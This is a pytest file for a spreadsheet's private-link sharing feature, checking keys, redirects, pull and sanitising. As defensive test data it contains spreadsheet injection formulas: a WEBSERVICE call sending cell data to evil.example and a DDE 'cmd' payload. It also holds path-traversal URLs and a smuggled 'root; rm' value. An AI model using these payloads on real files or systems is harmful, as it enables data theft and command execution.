"""Sheets E (ORCH-3173): share by private link, the partner page's API, --remote, pull, reset, unshare.

The real bundle (`share.build_bundle`) runs behind a stand-in for publish (fakepublish.py) that answers the private
link with the redirect to the secret address, like the real server."""

import json
import os
import stat
import urllib.error
import urllib.request
from pathlib import Path

import fakepublish
import pytest

from orch_sheets import book, share, store


@pytest.fixture
def pub(tmp_path, monkeypatch):
    fakepublish.env_clear(monkeypatch)
    fp = fakepublish.FakePublish(tmp_path / "pub", monkeypatch)
    monkeypatch.setattr("orch_sheets.orchcli._run", fp.run)
    monkeypatch.setenv("ORCH_AGENT", "claude")
    yield fp
    fp.close()


@pytest.fixture
def cli(ws, capsys, monkeypatch):
    from orch_sheets.cli import main

    monkeypatch.setenv("ORCH_ROOT", str(ws))

    def run(*argv):
        code = main([*argv, "--json"])
        return code, json.loads(capsys.readouterr().out)

    return run


def call(url, key=None, body=None, method=None):
    """(status, parsed JSON or bytes) of one request to the app through the fake publish."""
    headers = {"Authorization": "Bearer " + key} if key else {}
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            raw, code, ctype = r.read(), r.status, r.headers.get("Content-Type", "")
    except urllib.error.HTTPError as e:
        raw, code, ctype = e.read(), e.code, e.headers.get("Content-Type", "")
    return code, (json.loads(raw) if "json" in ctype else raw)


def opened(link):
    """A partner opening the link: follow publish's redirect to the secret address, keep the key from after #."""
    base, _, frag = link.partition("#k=")
    with urllib.request.urlopen(base, timeout=30) as r:
        url = r.geturl()
    return url, frag


def test_share_gives_a_private_link_with_a_key_after_the_hash(ws, pub, cli):
    code, out = cli("share", "travel-budget")
    assert code == 0, out
    assert out["did"] == "shared" and out["can"] == "change"
    base, _, key = out["link"].partition("#k=")
    assert "?token=apv_" in base and len(key) >= 40
    # the keys went to publish through stdin, never on a command line
    env_calls = [c for c in pub.calls if c[:3] == ["publish", "env", "set"]]
    assert [c[4] for c in env_calls] == ["SHEET_EDIT_KEY", "SHEET_VIEW_KEY", "SHEET_HELPER_KEY"]
    assert not any(k in " ".join(c) for c in pub.calls for k in pub.stdin)
    assert key in pub.stdin
    # kept here, private, out of the registry the page reads
    f = ws / ".orch" / "addons" / "sheets" / "shares.json"
    if os.name != "nt":
        assert stat.S_IMODE(f.stat().st_mode) == 0o600
    assert key not in (ws / ".orch" / "addons" / "sheets" / "sheets.json").read_text()
    assert store.get(ws, "travel-budget")["shared"] is True
    # the upload holds no key and only this one sheet
    code_dir = pub.apps[out["app"]]["code"]
    blob = b"".join(p.read_bytes() for p in code_dir.rglob("*") if p.is_file())
    assert not any(k.encode() in blob for k in pub.stdin)
    assert sorted(p.name for p in (code_dir / "seed").iterdir()) == ["sheet.xlsx", "state.json"]
    assert "auth = true" in (code_dir / "app.toml").read_text()


def test_partner_types_with_a_name_and_the_helper_reads_it_with_remote(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    code, sheet = call(url + "api/sheet", key)
    assert code == 200 and sheet["role"] == "edit" and sheet["title"]
    assert sheet["rows"][0][0]["v"] == "Country"
    # no name: refused in plain words
    code, err = call(url + "api/set", key, {"cells": {"E3": "600"}, "rev": sheet["rev"]})
    assert code == 400 and "name" in err["error"]
    code, res = call(url + "api/set", key, {"cells": {"E3": "600"}, "rev": sheet["rev"], "name": " Mara\n"})
    assert code == 200 and res["changed"] == ["E3"]
    # a stale revision is refused
    code, err = call(url + "api/set", key, {"cells": {"E3": "700"}, "rev": sheet["rev"], "name": "Mara"})
    assert code == 409 and err["rev"] == res["rev"]
    # the helper reads the partner's change with --remote
    code, got = cli("get", "travel-budget", "E3", "--remote")
    assert code == 0, got
    assert got["value"] == 600 and got["revision"] == res["rev"]
    code, rng = cli("range", "travel-budget", "A3:E3", "--remote")
    assert rng["cells"][0][0] == "Peru" and rng["cells"][0][4] == 600
    # the local file is older; a local read says so
    code, local = cli("get", "travel-budget", "E3")
    assert local["value"] == 770 and "--remote" in local["note"]
    # changes on the page show the typed name, never the helper's own name
    _, sheet = call(url + "api/sheet", key)
    assert sheet["changes"][0]["who"] == {"kind": "link", "name": "Mara"}
    assert "by" not in sheet["changes"][0]


def test_a_local_write_is_refused_once_shared_and_remote_set_writes_there(ws, pub, cli):
    cli("share", "travel-budget")
    code, err = cli("set", "travel-budget", "E3", "600")
    assert code == 2 and err["code"] == "shared" and "--remote" in err["error"]
    with pytest.raises(store.Shared):
        store.set_cell(ws, "travel-budget", 0, "E3", "600", by="human:dashboard")
    code, out = cli("set", "travel-budget", "E3", "650", "--remote")
    assert code == 0, out
    assert out["changed"] == ["E3"] and out["values"]["E3"] == 650
    code, out = cli("set", "travel-budget", "E3", "660", "--remote", "--if-revision", "0")
    assert code == 2 and out["code"] == "conflict"


def test_view_only_link_can_look_but_never_write(ws, pub, cli):
    cli("share", "travel-budget")
    code, out = cli("share", "travel-budget", "--view-only")
    assert code == 0 and out["did"] == "kept" and out["can"] == "look"
    url, key = opened(out["link"])
    code, sheet = call(url + "api/sheet", key)
    assert code == 200 and sheet["role"] == "view"
    code, err = call(url + "api/set", key, {"cells": {"A1": "x"}, "rev": sheet["rev"], "name": "Eve"})
    assert code == 403 and "only look" in err["error"]
    code, data = call(url + "api/xlsx", key)
    assert code == 200 and data[:2] == b"PK"


def test_keys_are_checked_on_every_call(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    for path in ("api/sheet", "api/xlsx", "api/changes", "api/state"):
        assert call(url + path)[0] == 401
        assert call(url + path, key[:-1] + ("A" if key[-1] != "A" else "B"))[0] == 401
    assert call(url + "api/set", None, {"cells": {"A1": "x"}, "rev": 0, "name": "x"})[0] == 401
    # the publish token alone (the link without its key) opens the page but no data
    assert call(url)[0] == 200
    # only fixed files are served: nothing of the code, the seed or the data folder
    for path in (
        "main.py",
        "book.py",
        "seed/sheet.xlsx",
        "kit/../main.py",
        "web/partner.js",
        "state.json",
        "sheet.xlsx",
        "app.toml",
        "%2e%2e/main.py",
    ):
        assert call(url + path, key)[0] == 404, path


def test_no_keys_on_the_server_means_no_access(ws, pub, cli, monkeypatch):
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    monkeypatch.delenv("SHEET_EDIT_KEY")
    assert call(url + "api/sheet", key)[0] == 401
    monkeypatch.setenv("SHEET_EDIT_KEY", "short")
    assert call(url + "api/sheet", "short")[0] == 401


def test_reset_stops_every_old_link(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    old_url, old_key = opened(out["link"])
    old_link = out["link"]
    cli("get", "travel-budget", "A1", "--remote")  # the helper knows the secret address now
    code, new = cli("share", "travel-budget", "--reset")
    assert code == 0 and new["did"] == "reset" and new["link"] != old_link
    assert call(old_url + "api/sheet", old_key)[0] == 401  # the old secret address is gone
    new_url, new_key = opened(new["link"])
    assert call(new_url + "api/sheet", old_key)[0] == 401  # and the old key too
    assert call(new_url + "api/sheet", new_key)[0] == 200
    with pytest.raises(urllib.error.HTTPError):
        opened(old_link)
    # the helper finds the new secret address by itself
    code, got = cli("get", "travel-budget", "A1", "--remote")
    assert code == 0 and got["value"] == "Country"


def test_pull_brings_the_shared_copy_and_who_changed_it(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    _, sheet = call(url + "api/sheet", key)
    call(url + "api/set", key, {"cells": {"E3": "600"}, "rev": sheet["rev"], "name": "Mara"})
    cli("set", "travel-budget", "F3", "550", "--remote")
    code, res = cli("pull", "travel-budget")
    assert code == 0, res
    assert res["changes"] == 2 and res["revision"] == sheet["rev"] + 2
    assert store.get(ws, "travel-budget")["rev"] == res["revision"]
    _, hist = cli("history", "travel-budget")
    whos = [c["by"] for c in hist["changes"] if c.get("what") == "cell"]
    assert "link:Mara" in whos and "agent:claude" in whos
    # a second pull brings no change twice
    _, res2 = cli("pull", "travel-budget")
    assert res2["changes"] == 0


def test_unshare_brings_it_back_and_closes_the_link(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    _, sheet = call(url + "api/sheet", key)
    call(url + "api/set", key, {"cells": {"E3": "600"}, "rev": sheet["rev"], "name": "Mara"})
    code, res = cli("unshare", "travel-budget")
    assert code == 0, res
    assert res["stopped"] and out["app"] not in pub.apps
    assert store.get(ws, "travel-budget")["shared"] is False
    assert share.share_of(ws, "travel-budget") is None
    code, got = cli("get", "travel-budget", "E3")
    assert got["value"] == 600 and "note" not in got
    code, done = cli("set", "travel-budget", "E3", "610")
    assert code == 0, done


def test_the_ticket_gets_the_address_without_any_key(ws, pub, cli):
    reg = store._registry(ws)
    reg["travel-budget"] = {
        **reg.get("travel-budget", {}),
        "path": "sheets/travel-budget.xlsx",
        "ticket": "t_abc123",
        "ticket_key": "ORCH-7",
    }
    store._write_registry(ws, reg)
    code, out = cli("share", "travel-budget")
    assert code == 0 and out["ticket"] == "ORCH-7"
    ref = pub.refs[0]
    assert ref[:4] == ["ref", "add", "ORCH-7", ref[3]]
    assert "token" not in ref[3] and "#" not in ref[3] and ref[3].endswith(f"/a/{out['app']}/")


def test_share_refuses_files_orch_cannot_keep_and_big_ones(ws, pub, cli, monkeypatch):
    monkeypatch.setattr(share, "MAX_SHARE_CELLS", 10)
    code, err = cli("share", "travel-budget")
    assert code == 2 and "20,000" in err["error"]
    assert not pub.apps and not store.get(ws, "travel-budget")["shared"]


def test_publish_not_connected_says_so(ws, cli, monkeypatch):
    import subprocess

    def refuse(argv, **kw):
        return subprocess.CompletedProcess(
            argv, 2, json.dumps({"error": "This folder is not connected to a publish server yet."}), ""
        )

    monkeypatch.setattr("orch_sheets.orchcli._run", refuse)
    code, err = cli("share", "travel-budget")
    assert code == 2 and "not connected" in err["error"]
    assert not store.get(ws, "travel-budget")["shared"]


def test_remote_never_follows_a_redirect_to_another_server(ws, pub, cli, monkeypatch):
    cli("share", "travel-budget")
    entry = share.share_of(ws, "travel-budget")

    def evil(req, follow=False):
        raise urllib.error.HTTPError(
            req.full_url, 302, "Found", {"Location": "https://evil.example/a/x/~c/"}, None
        )

    monkeypatch.setattr(share, "_open", evil)
    with pytest.raises(share.Refused, match="somewhere else"):
        share._cap(ws, "travel-budget", entry, fresh=True)


def test_new_keys_never_hold_what_publish_drops():
    for _ in range(200):
        k = share.new_key()
        assert len(k) >= 40 and "apv_" not in k.lower() and "orp_" not in k.lower()
    name = share.app_name("a-very-long-sheet-name-that-goes-on-and-on-forever")
    assert share.NAME_RE.match(name) and len(name) <= 40


def test_partner_page_writes_text_only():
    js = (Path(share.APP) / "web" / "partner.js").read_text()
    assert "innerHTML" not in js and "localStorage" not in js and "document.cookie" not in js
    html = (Path(share.APP) / "web" / "partner.html").read_text()
    assert "<style" not in html and "<script>" not in html


def test_unshare_keeps_the_keys_unless_publish_lists_the_app_as_gone(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    pub.refuse_delete = True  # publish says no, the app is still there
    code, err = cli("unshare", "travel-budget", "--discard")
    assert code == 2 and "Nothing was forgotten" in err["error"]
    assert share.share_of(ws, "travel-budget") and store.get(ws, "travel-budget")["shared"]
    pub.apps.pop(out["app"])["server"].shutdown()  # gone on the server (expired, deleted by the admin)
    code, res = cli("unshare", "travel-budget", "--discard")
    assert code == 0 and res["stopped"]
    assert share.share_of(ws, "travel-budget") is None


def test_the_upload_passes_publishs_secret_check_and_keeps_the_page_style(ws, tmp_path):
    """publish no longer reads file contents (ORCH-4021), but the bundle is still kept clean for the file scanner
    every other door runs (secretscan.find per file), so a shared sheet page could also be sent by relay."""
    from orch import secretscan

    d = share.build_bundle(ws, store.get(ws, "travel-budget"), "sheet-travel-budget-abc123", tmp_path / "b")
    for f in d.rglob("*"):
        if not f.is_file() or f.suffix == ".xlsx":
            continue
        for blob, labels in secretscan.passes(f.read_bytes()):
            text = blob.decode("utf-8", "replace")
            hits = secretscan.find(
                text,
                ws,
                strict=False,
                labels=labels,
                code=secretscan.is_code(f.name),
                shape=True,
                test=False,
                markup=secretscan.is_markup(f.name),
            )
            assert not hits, (f.name, [(h["line"], h["kind"]) for h in hits])
    css = (d / "kit" / "widgets.css").read_text()
    assert ".sheet-grid td.is-sel" in css and ".change-list" in css and ".session-dock" not in css
    assert len(css) < 60_000
    comp = (d / "kit" / "components.css").read_text()
    assert ".btn" in comp and ".card" in comp and "body" in comp


# ---- what the adversarial review found (ORCH-3173) ----


def test_a_look_only_share_has_no_edit_key_until_reset(ws, pub, cli):
    code, out = cli("share", "travel-budget", "--view-only")
    assert code == 0 and out["can"] == "look"
    assert "SHEET_EDIT_KEY" not in pub.apps[out["app"]]["env"]
    assert "edit" not in share.share_of(ws, "travel-budget")["keys"]
    url, key = opened(out["link"])
    assert call(url + "api/sheet", key)[1]["role"] == "view"
    # asking for a link that can change never hands out one silently
    code, err = cli("share", "travel-budget")
    assert code == 2 and "--reset" in err["error"]
    code, out2 = cli("share", "travel-budget", "--reset")
    assert code == 0 and out2["can"] == "change"
    url2, key2 = opened(out2["link"])
    assert call(url2 + "api/sheet", key2)[1]["role"] == "edit"
    assert call(url2 + "api/sheet", key)[0] == 401
    # and back to look only: the edit key is taken off the server
    code, out3 = cli("share", "travel-budget", "--reset", "--view-only")
    assert code == 0 and "SHEET_EDIT_KEY" not in pub.apps[out["app"]]["env"]
    url3, _ = opened(out3["link"])
    assert call(url3 + "api/sheet", key2)[0] == 401


def test_settings_on_a_shared_sheet_are_applied_not_dropped(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    code, again = cli("share", "travel-budget", "--private-network", "--days", "3")
    assert code == 0
    settings = [c for c in pub.calls if c[:2] == ["publish", "settings"]][-1]
    assert "--private" in settings and settings[settings.index("--days") + 1] == "3"
    assert again["link"] != out["link"]  # a new reach is a new private link
    assert share.share_of(ws, "travel-budget")["private"] is True


def test_hidden_tabs_are_never_shared(ws, pub, cli):
    from orch_sheets import book

    path = ws / "sheets" / "travel-budget.xlsx"
    m = book.load(path)
    m.new_sheet()
    m.set_user_input(2, 1, 1, "salaries")
    m.hide_sheet(2) if hasattr(m, "hide_sheet") else m.set_sheet_state(2, "hidden")
    book.write_bytes(bytes(m.to_xlsx()), path)
    code, err = cli("share", "travel-budget")
    assert code == 2 and "hidden tabs" in err["error"]
    assert not pub.apps


def test_the_shared_copy_is_the_engines_file_not_the_original(ws, tmp_path):
    import zipfile

    path = ws / "sheets" / "travel-budget.xlsx"
    with zipfile.ZipFile(path, "a") as z:  # a part orch does not know, e.g. a property with the author's name
        z.writestr("customXml/item9.xml", "<x>Severin private note</x>")
    d = share.build_bundle(ws, store.get(ws, "travel-budget"), "sheet-x-abc123", tmp_path / "b")
    seed = zipfile.ZipFile(d / "seed" / "sheet.xlsx")
    assert "customXml/item9.xml" not in seed.namelist()
    assert not any(b"private note" in seed.read(n) for n in seed.namelist())


def test_partner_writes_have_limits(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    _, sheet = call(url + "api/sheet", key)
    code, err = call(url + "api/set", key, {"cells": {"ZZZ9999999": "x"}, "rev": sheet["rev"], "name": "M"})
    assert code == 400
    many = {f"A{i}": "x" for i in range(1, 1002)}
    assert call(url + "api/set", key, {"cells": many, "rev": sheet["rev"], "name": "M"})[0] == 400
    pub.apps[out["app"]]["mod"].MAX_FILLED = 10
    code, err = call(url + "api/set", key, {"cells": {"K1": "x"}, "rev": sheet["rev"], "name": "M"})
    assert code == 413 and "full" in err["error"]


def test_remote_refuses_odd_secret_addresses(ws, pub, cli, monkeypatch):
    cli("share", "travel-budget")
    entry = share.share_of(ws, "travel-budget")
    app = entry["app"]
    for loc in (f"/a/{app}/~c/../../other/", f"/a/{app}/~c%2f..%2fx/", f"/a/{app}/~c/x/y/"):

        def moved(req, follow=False, loc=loc):
            raise urllib.error.HTTPError(req.full_url, 302, "Found", {"Location": loc}, None)

        monkeypatch.setattr(share, "_open", moved)
        with pytest.raises(share.Refused, match="somewhere else"):
            share._cap(ws, "travel-budget", entry, fresh=True)


def test_remote_sends_its_key_only_over_https(ws, pub, cli):
    cli("share", "travel-budget")
    entry = dict(share.share_of(ws, "travel-budget"))
    entry["link"] = entry["link"].replace("http://127.0.0.1", "http://sheets.example.org")
    with pytest.raises(share.Refused, match="https"):
        share._cap(ws, "travel-budget", entry, fresh=True)


def test_the_change_list_stays_small(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    mod = pub.apps[out["app"]]["mod"]
    mod.LOG_BYTES = 20_000
    rev = call(url + "api/sheet", key)[1]["rev"]
    for n in range(4):
        cells = {f"K{i}": f"{n}" + "x" * 3000 for i in range(1, 30)}
        code, res = call(url + "api/set", key, {"cells": cells, "rev": rev, "name": "M"})
        assert code == 200, res
        rev = res["rev"]
    log = pub.apps[out["app"]]["data"] / "changes.jsonl"
    assert log.stat().st_size <= 20_000
    assert all(len(json.loads(x)["new"]) <= 201 for x in log.read_text().splitlines())


def test_pull_makes_formulas_typed_on_the_link_that_reach_outside_plain_text(ws, pub, cli):
    """ORCH-3854 (R3.2): a partner typed =HYPERLINK / =WEBSERVICE on the link; pull wrote them into the owner's
    file, where Excel runs them. They come back as plain text now and the person is told; the owner's own formula
    of the same kind, there before sharing, stays."""
    model = book.load(ws / "sheets" / "travel-budget.xlsx")
    model.set_user_input(0, 20, 1, '=HYPERLINK("https://example.org/plan","Plan")')
    model.evaluate()
    book.save(model, ws / "sheets" / "travel-budget.xlsx")
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    _, sheet = call(url + "api/sheet", key)
    typed = {
        "E3": '=HYPERLINK("https://evil.example/x","Click")',
        "F3": '=WEBSERVICE("https://evil.example/?d="&A2)',
        "G3": "=SUM(1,2)",
        "H3": '="a|b"',
    }
    code, _ = call(url + "api/set", key, {"cells": typed, "rev": sheet["rev"], "name": "Mara"})
    assert code == 200
    code, res = cli("pull", "travel-budget")
    assert code == 0, res
    assert res["made_plain"] == ["Budget!E3", "Budget!F3"]
    got = book.load(ws / "sheets" / "travel-budget.xlsx")
    assert got.get_cell_content(0, 3, 5) == "'" + typed["E3"]
    assert got.get_cell_content(0, 3, 6).lower() == "'" + typed["F3"].lower()
    assert got.get_cell_content(0, 3, 7) == "=SUM(1,2)" and got.get_cell_content(0, 3, 8) == '="a|b"'
    assert got.get_cell_content(0, 20, 1).startswith("=HYPERLINK(")  # the owner's own
    _, hist = cli("history", "travel-budget")
    assert any(c.get("what") == "safety" and "Budget!E3" in c.get("text", "") for c in hist["changes"])


@pytest.mark.parametrize(
    "text, outside",
    [
        ('=HYPERLINK("x")', True),
        ("=_xlfn.WEBSERVICE(A1)", True),
        ("=_xlws.WEBSERVICE(A1)", True),
        ('=SUM(INDIRECT("B"&1))', True),
        ("=cmd|' /C calc'!A0", True),
        ("='[other.xlsx]Sheet1'!A1", True),
        ('=CONCAT("HYPERLINK(", "|")', False),
        ("=SUM(A1:A3)", False),
        ("+cmd|' /C calc'!A0", False),  # text, not a formula: it runs nowhere
        (5, False),
    ],
)
def test_reaches_outside(text, outside):
    assert share.reaches_outside(text) is outside


def test_a_sign_in_page_in_between_is_not_taken_for_a_gone_sheet(ws, pub, cli):
    """ORCH-3854: any non-JSON 401/403/404 on the retry said 'not there any more, unshare --discard', also when a
    proxy or sign-in page answered. Only publish's own list says it is gone."""
    _, out = cli("share", "travel-budget")
    app = pub.apps[out["app"]]
    app["token"], app["cap"] = "apv_other", "0" * 32  # every address answers publish's 401 page now
    code, err = cli("get", "travel-budget", "A1", "--remote")
    assert code == 2 and "something in between" in err["error"] and "--discard" not in err["error"]
    pub.apps.pop(out["app"])["server"].shutdown()  # really gone: publish no longer lists it
    code, err = cli("get", "travel-budget", "A1", "--remote")
    assert code == 2 and "not there any more" in err["error"]


def test_a_broken_shares_list_is_refused_not_written_over(ws, pub, cli):
    f = store._state(ws) / "shares.json"
    f.write_bytes(b"{broken")
    code, err = cli("share", "travel-budget")
    assert code == 2 and "nothing was changed" in err["error"]
    assert f.read_bytes() == b"{broken"


def test_unshare_with_a_broken_list_closes_nothing(ws, pub, cli):
    _, out = cli("share", "travel-budget")
    (store._state(ws) / "sheets.json").write_bytes(b"{broken")
    code, err = cli("unshare", "travel-budget", "--discard")
    assert code == 2 and "nothing was changed" in err["error"]
    assert out["app"] in pub.apps


def test_pull_preview_says_what_comes_in_and_changes_nothing(ws, pub, cli):
    """ORCH-3872: before pull, one line says what it brings in ('3 changes from Anna, 1 formula')."""
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    _, sheet = call(url + "api/sheet", key)
    code, res = call(
        url + "api/set",
        key,
        {"cells": {"E3": "600", "F3": "=E3*2", "G3": "7"}, "rev": sheet["rev"], "name": "Anna"},
    )
    assert code == 200
    cli("set", "travel-budget", "H3", "550", "--remote")
    before = (ws / "sheets" / "travel-budget.xlsx").read_bytes()
    log = ws / ".orch" / "addons" / "sheets" / "changes.jsonl"
    log_before = log.read_bytes()
    code, pre = cli("pull", "travel-budget", "--preview")
    assert code == 0, pre
    assert pre["text"] == "3 changes from Anna, 1 from a helper, 1 formula"
    assert pre["changes"] == 4 and pre["formulas"] == 1 and pre["made_plain"] == []
    assert pre["by"] == [{"name": "Anna", "changes": 3}, {"name": "a helper", "changes": 1}]
    assert pre["changed_here"] is False and pre["revision"] == sheet["rev"] + 2
    # nothing here changed
    assert (ws / "sheets" / "travel-budget.xlsx").read_bytes() == before and log.read_bytes() == log_before
    # pull brings the same; the link's write of three cells is ONE line here (ORCH-3872)
    _, res = cli("pull", "travel-budget")
    assert res["changes"] == 4
    _, hist = cli("history", "travel-budget")
    anna = [c for c in hist["changes"] if c["by"] == "link:Anna"]
    assert len(anna) == 1 and anna[0]["what"] == "cells" and anna[0]["count"] == 3
    assert anna[0]["text"] == "changed E3, F3 and G3"
    assert [c["new"] for c in anna[0]["cells"]] == ["600", "=E3*2", "7"]
    # and after it, the preview has nothing new
    _, pre = cli("pull", "travel-budget", "--preview")
    assert pre["changes"] == 0 and pre["text"] == "Nothing new on the link since the last pull"


def test_pull_preview_names_formulas_it_makes_plain_and_an_outside_change(ws, pub, cli, capsys):
    from orch_sheets.cli import main

    cli("set", "travel-budget", "K1", "x")  # orch knows the file's fingerprint from its own write
    _, out = cli("share", "travel-budget")
    url, key = opened(out["link"])
    _, sheet = call(url + "api/sheet", key)
    call(
        url + "api/set",
        key,
        {"cells": {"E3": '=HYPERLINK("https://evil.example","x")'}, "rev": sheet["rev"], "name": "Anna"},
    )
    with open(ws / "sheets" / "travel-budget.xlsx", "ab") as f:  # changed outside orch after sharing
        f.write(b"\0")
    _, pre = cli("pull", "travel-budget", "--preview")
    assert pre["text"] == "1 change from Anna, 1 formula"
    assert pre["made_plain"] == ["Budget!E3"] and pre["changed_here"] is True
    assert main(["pull", "travel-budget", "--preview"]) == 0
    words = capsys.readouterr().out
    assert "1 change from Anna, 1 formula." in words and "plain text: Budget!E3" in words
    assert "keeps a backup" in words and "Next: orch sheets pull travel-budget" in words


def test_the_links_change_list_is_untrusted_when_pulled():
    """ORCH-3872 review: odd values in the link's list never crash pull or land in the change list as they are."""
    fresh = [
        {
            "rev": 5,
            "ref": "a1",
            "tab": [0],
            "by": "link:Ann\x1b[2Ja",
            "old": {"x": [1] * 9},
            "new": "y" * 900,
        },
        {"rev": 5, "ref": "B1", "tab": [0], "by": "link:Ann\x1b[2Ja", "new": ["z"], "at": "soon"},
        {"rev": 6, "ref": "C1", "tab": True, "by": "root; rm", "new": "1"},
        {"rev": 7, "ref": "../x", "by": "link:Bo", "new": "1"},
    ]
    lines = share._link_lines("s", fresh)
    assert [(x["what"], x["by"], x.get("tab")) for x in lines] == [
        ("cells", "link:Ann[2Ja", None),
        ("cell", "link:Someone", None),
    ]
    a, b = lines
    assert a["cells"][0] == {"ref": "A1", "old": None, "new": "y" * store.LOG_TEXT + "…"}
    assert a["cells"][1] == {"ref": "B1", "new": None} and "at" not in a
    assert b["ref"] == "C1"
    json.dumps(lines)  # plain values only
